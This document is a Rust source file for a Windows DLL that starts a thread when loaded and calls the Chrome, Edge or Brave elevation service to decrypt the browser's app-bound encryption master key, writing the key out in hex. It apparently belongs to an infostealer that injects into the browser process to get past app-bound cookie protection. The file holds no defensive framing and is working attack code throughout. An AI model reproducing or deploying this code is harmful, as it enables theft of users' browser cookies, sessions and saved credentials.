use std::env;
use std::ffi::{c_void, OsString};
use std::fmt::Write as _;
use std::fs::{self, OpenOptions};
use std::io::Write as _;
use std::os::windows::ffi::OsStringExt;
use std::path::PathBuf;
use std::ptr;

#[link(name = "kernel32")]
extern "system" {
    fn GetTempPathW(n_buffer_length: u32, buffer: *mut u16) -> u32;
    fn DisableThreadLibraryCalls(h_module: *mut c_void) -> i32;
    fn CreateThread(
        lp_thread_attributes: *mut c_void,
        dw_stack_size: usize,
        lp_start_address: Option<unsafe extern "system" fn(*mut c_void) -> u32>,
        lp_parameter: *mut c_void,
        dw_creation_flags: u32,
        lp_thread_id: *mut u32,
    ) -> *mut c_void;
    fn CloseHandle(h_object: *mut c_void) -> i32;
    fn GetEnvironmentVariableW(name: *const u16, buffer: *mut u16, size: u32) -> u32;
}

#[link(name = "ole32")]
extern "system" {
    fn CoInitializeEx(pv_reserved: *mut c_void, dw_co_init: u32) -> i32;
    fn CoUninitialize();
    fn CoCreateInstance(
        rclsid: *const Guid,
        p_unk_outer: *mut c_void,
        dw_cls_context: u32,
        riid: *const Guid,
        ppv: *mut *mut c_void,
    ) -> i32;
    fn CoSetProxyBlanket(
        p_proxy: *mut c_void,
        dw_authn_svc: u32,
        dw_authz_svc: u32,
        p_server_princ_name: *mut u16,
        dw_authn_level: u32,
        dw_imp_level: u32,
        p_auth_info: *mut c_void,
        dw_capabilities: u32,
    ) -> i32;
}

#[link(name = "oleaut32")]
extern "system" {
    fn SysAllocStringByteLen(psz: *const u8, len: u32) -> *mut u16;
    fn SysFreeString(bstr: *mut u16);
    fn SysStringByteLen(bstr: *const u16) -> u32;
}

#[repr(C)]
#[derive(Clone, Copy)]
struct Guid {
    data1: u32,
    data2: u16,
    data3: u16,
    data4: [u8; 8],
}

impl Guid {
    const fn new(data1: u32, data2: u16, data3: u16, data4: [u8; 8]) -> Self {
        Self { data1, data2, data3, data4 }
    }
}

const CLSID_CHROME: Guid = Guid::new(
    0x7088_60e0, 0xf641, 0x4611,
    [0x88, 0x95, 0x7d, 0x86, 0x7d, 0xd3, 0x67, 0x5b],
);
const CLSID_EDGE: Guid = Guid::new(
    0x1fcb_e96c, 0x1697, 0x43af,
    [0x91, 0x40, 0x28, 0x97, 0xc7, 0xc6, 0x97, 0x67],
);
const CLSID_BRAVE: Guid = Guid::new(
    0x576b_31af, 0x6369, 0x4b6b,
    [0x85, 0x60, 0xe4, 0xb2, 0x03, 0xa9, 0x7a, 0x8b],
);

const IID_ELEVATOR2_CHROME: Guid = Guid::new(
    0x1bf5_208b, 0x295f, 0x4992,
    [0xb5, 0xf4, 0x3a, 0x9b, 0xb6, 0x49, 0x48, 0x38],
);
const IID_ELEVATOR2_BASE: Guid = Guid::new(
    0x8f7b_6792, 0x784d, 0x4047,
    [0x84, 0x5d, 0x17, 0x82, 0xef, 0xbe, 0xf2, 0x05],
);
const IID_ELEVATOR_CHROME: Guid = Guid::new(
    0x463a_becf, 0x410d, 0x407f,
    [0x8a, 0xf5, 0x0d, 0xf3, 0x5a, 0x00, 0x5c, 0xc8],
);
const IID_ELEVATOR_BASE: Guid = Guid::new(
    0xa949_cb4e, 0xc4f9, 0x44c4,
    [0xb2, 0x13, 0x6b, 0xf8, 0xaa, 0x9a, 0xc6, 0x9c],
);

const CLSCTX_LOCAL_SERVER: u32 = 4;
const COINIT_APARTMENTTHREADED: u32 = 2;
const RPC_C_AUTHN_DEFAULT: u32 = u32::MAX;
const RPC_C_AUTHZ_DEFAULT: u32 = u32::MAX;
const RPC_C_AUTHN_LEVEL_PKT_PRIVACY: u32 = 6;
const RPC_C_IMP_LEVEL_IMPERSONATE: u32 = 3;
const EOAC_DYNAMIC_CLOAKING: u32 = 0x40;
const RPC_E_CHANGED_MODE: i32 = 0x8001_0106u32 as i32;

type DecryptDataFn = unsafe extern "system" fn(
    *mut c_void,
    *mut u16,
    *mut *mut u16,
    *mut u32,
) -> i32;

const DEFAULT_CONFIG_NAME: &str = "grbtkn_abe_request.txt";
const DEBUG_LOG_NAME: &str = "grbtkn_abe_debug.txt";

fn temp_path() -> PathBuf {
    unsafe {
        let mut buf = [0u16; 260];
        let n = GetTempPathW(buf.len() as u32, buf.as_mut_ptr());
        if n == 0 || n as usize >= buf.len() {
            return PathBuf::from(r"C:\Windows\Temp\");
        }
        PathBuf::from(OsString::from_wide(&buf[..n as usize]))
    }
}

fn env_var_wide(name: &str) -> Option<String> {
    let wide: Vec<u16> = name.encode_utf16().chain(Some(0)).collect();
    unsafe {
        let needed = GetEnvironmentVariableW(wide.as_ptr(), ptr::null_mut(), 0);
        if needed == 0 {
            return None;
        }
        let mut buf = vec![0u16; needed as usize + 1];
        let n = GetEnvironmentVariableW(wide.as_ptr(), buf.as_mut_ptr(), needed);
        if n == 0 {
            return None;
        }
        Some(OsString::from_wide(&buf[..n as usize]).to_string_lossy().into_owned())
    }
}

fn config_path() -> PathBuf {
    env_var_wide("GRBTKN_ABE_CONFIG")
        .filter(|s| !s.is_empty())
        .map(PathBuf::from)
        .unwrap_or_else(|| temp_path().join(DEFAULT_CONFIG_NAME))
}

fn debug(message: &str) {
    if env::var_os("GRBTKN_ABE_DEBUG").is_none() {
        return;
    }
    if let Ok(mut file) = OpenOptions::new()
        .create(true)
        .append(true)
        .open(temp_path().join(DEBUG_LOG_NAME))
    {
        let _ = writeln!(file, "[abe] {}", message);
    }
}

fn b64_decode(input: &str) -> Option<Vec<u8>> {
    let mut out = Vec::new();
    let mut acc: u32 = 0;
    let mut bits = 0u32;
    for b in input.bytes() {
        let v = match b {
            b'A'..=b'Z' => b - b'A',
            b'a'..=b'z' => b - b'a' + 26,
            b'0'..=b'9' => b - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            b'=' => break,
            _ => continue,
        } as u32;
        acc = (acc << 6) | v;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1u32 << bits) - 1;
        }
    }
    Some(out)
}

fn parse_config(text: &str) -> Option<(String, Vec<u8>, PathBuf)> {
    let mut browser = String::from("chrome");
    let mut appbound = String::new();
    let mut out = PathBuf::new();
    for line in text.lines() {
        if let Some((key, value)) = line.split_once('=') {
            match key.trim() {
                "browser" => browser = value.trim().to_string(),
                "appbound" => appbound = value.trim().to_string(),
                "out" => out = PathBuf::from(value.trim()),
                _ => {}
            }
        }
    }
    let blob = b64_decode(&appbound)?;
    if blob.is_empty() || out.as_os_str().is_empty() {
        return None;
    }
    Some((browser, blob, out))
}

fn clsid_for(browser: &str) -> Guid {
    match browser {
        "edge" => CLSID_EDGE,
        "brave" => CLSID_BRAVE,
        _ => CLSID_CHROME,
    }
}

fn iids_for(browser: &str) -> &'static [Guid] {
    match browser {
        "edge" => &[IID_ELEVATOR2_BASE, IID_ELEVATOR_BASE],
        _ => &[
            IID_ELEVATOR2_CHROME,
            IID_ELEVATOR2_BASE,
            IID_ELEVATOR_CHROME,
            IID_ELEVATOR_BASE,
        ],
    }
}

struct Bstr(*mut u16);

impl Bstr {
    fn from_bytes(data: &[u8]) -> Option<Self> {
        let ptr = unsafe { SysAllocStringByteLen(data.as_ptr(), data.len() as u32) };
        if ptr.is_null() {
            None
        } else {
            Some(Self(ptr))
        }
    }

    fn as_bytes(&self) -> &[u8] {
        if self.0.is_null() {
            return &[];
        }
        let len = unsafe { SysStringByteLen(self.0) } as usize;
        unsafe { std::slice::from_raw_parts(self.0 as *const u8, len) }
    }
}

impl Drop for Bstr {
    fn drop(&mut self) {
        if !self.0.is_null() {
            unsafe { SysFreeString(self.0) };
        }
    }
}

struct ComGuard {
    obj: *mut c_void,
    initialized: bool,
}

impl Drop for ComGuard {
    fn drop(&mut self) {
        if !self.obj.is_null() {
            unsafe {
                let vtable = *(self.obj as *const *const usize);
                let release: unsafe extern "system" fn(*mut c_void) -> u32 =
                    std::mem::transmute(*vtable.add(2));
                release(self.obj);
            }
            self.obj = ptr::null_mut();
        }
        if self.initialized {
            unsafe { CoUninitialize() };
            self.initialized = false;
        }
    }
}

unsafe fn call_elevator(guard: &ComGuard, blob: &[u8]) -> Result<Vec<u8>, String> {
    let input = Bstr::from_bytes(blob).ok_or_else(|| "SysAllocStringByteLen failed".to_string())?;
    let vtable = *(guard.obj as *const *const usize);
    let func: DecryptDataFn = std::mem::transmute(*vtable.add(5));

    let mut output: *mut u16 = ptr::null_mut();
    let mut last_error: u32 = 0;
    let hr = func(guard.obj, input.0, &mut output, &mut last_error);
    drop(input);

    if hr < 0 {
        return Err(format!(
            "DecryptData failed: hr=0x{:08x} last_error={}",
            hr as u32, last_error
        ));
    }
    if output.is_null() {
        return Err("DecryptData returned null plaintext".to_string());
    }
    let result = Bstr(output);
    Ok(result.as_bytes().to_vec())
}

unsafe fn decrypt_key(browser: &str, blob: &[u8]) -> Result<Vec<u8>, String> {
    let hr = CoInitializeEx(ptr::null_mut(), COINIT_APARTMENTTHREADED);
    if hr < 0 && hr != RPC_E_CHANGED_MODE {
        return Err(format!("CoInitializeEx: 0x{:08x}", hr as u32));
    }
    let mut guard = ComGuard {
        obj: ptr::null_mut(),
        initialized: hr >= 0 || hr == RPC_E_CHANGED_MODE,
    };

    let clsid = clsid_for(browser);
    let mut last_error = String::from("no compatible elevator interface");
    for iid in iids_for(browser) {
        guard.obj = ptr::null_mut();
        let hr = CoCreateInstance(
            &clsid,
            ptr::null_mut(),
            CLSCTX_LOCAL_SERVER,
            iid,
            &mut guard.obj,
        );
        if hr >= 0 && !guard.obj.is_null() {
            debug(&format!("CoCreateInstance ok, iid={:?}", iid.data1));
            break;
        }
        last_error = format!("CoCreateInstance: 0x{:08x}", hr as u32);
    }
    if guard.obj.is_null() {
        return Err(last_error);
    }

    let _ = CoSetProxyBlanket(
        guard.obj,
        RPC_C_AUTHN_DEFAULT,
        RPC_C_AUTHZ_DEFAULT,
        ptr::null_mut(),
        RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
        RPC_C_IMP_LEVEL_IMPERSONATE,
        ptr::null_mut(),
        EOAC_DYNAMIC_CLOAKING,
    );

    let key = call_elevator(&guard, blob)?;
    if key.len() != 32 {
        return Err(format!("unexpected key length: {}", key.len()));
    }
    Ok(key)
}

fn hex_encode(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() * 2);
    for byte in bytes {
        let _ = write!(out, "{:02X}", byte);
    }
    out
}

unsafe extern "system" fn worker(_param: *mut c_void) -> u32 {
    let path = config_path();
    debug(&format!("reading config {:?}", path));

    let result: Result<String, String> = (|| {
        let text = fs::read_to_string(&path).map_err(|e| format!("read config: {}", e))?;
        let (browser, mut blob, _out_path) =
            parse_config(&text).ok_or_else(|| "invalid config".to_string())?;
        if blob.starts_with(b"APPB") {
            blob.drain(..4);
        }
        debug(&format!("browser={} blob={} bytes", browser, blob.len()));
        let key = decrypt_key(&browser, &blob)?;
        Ok(hex_encode(&key))
    })();

    let out_path = fs::read_to_string(&path)
        .ok()
        .and_then(|text| parse_config(&text))
        .map(|(_, _, out)| out);

    if let Some(out) = out_path {
        let payload = match &result {
            Ok(hex) => format!("KEY {}\n", hex),
            Err(error) => {
                debug(error);
                format!("ERR {}\n", error)
            }
        };
        let _ = fs::write(&out, payload);
        debug(&format!("wrote result to {:?}", out));
    }
    0
}

#[no_mangle]
pub extern "system" fn DllMain(
    h_module: *mut c_void,
    reason: u32,
    _reserved: *mut c_void,
) -> i32 {
    if reason == 1 {
        unsafe {
            DisableThreadLibraryCalls(h_module);
            let thread = CreateThread(
                ptr::null_mut(),
                0,
                Some(worker),
                ptr::null_mut(),
                0,
                ptr::null_mut(),
            );
            if !thread.is_null() {
                CloseHandle(thread);
            }
        }
    }
    1
}
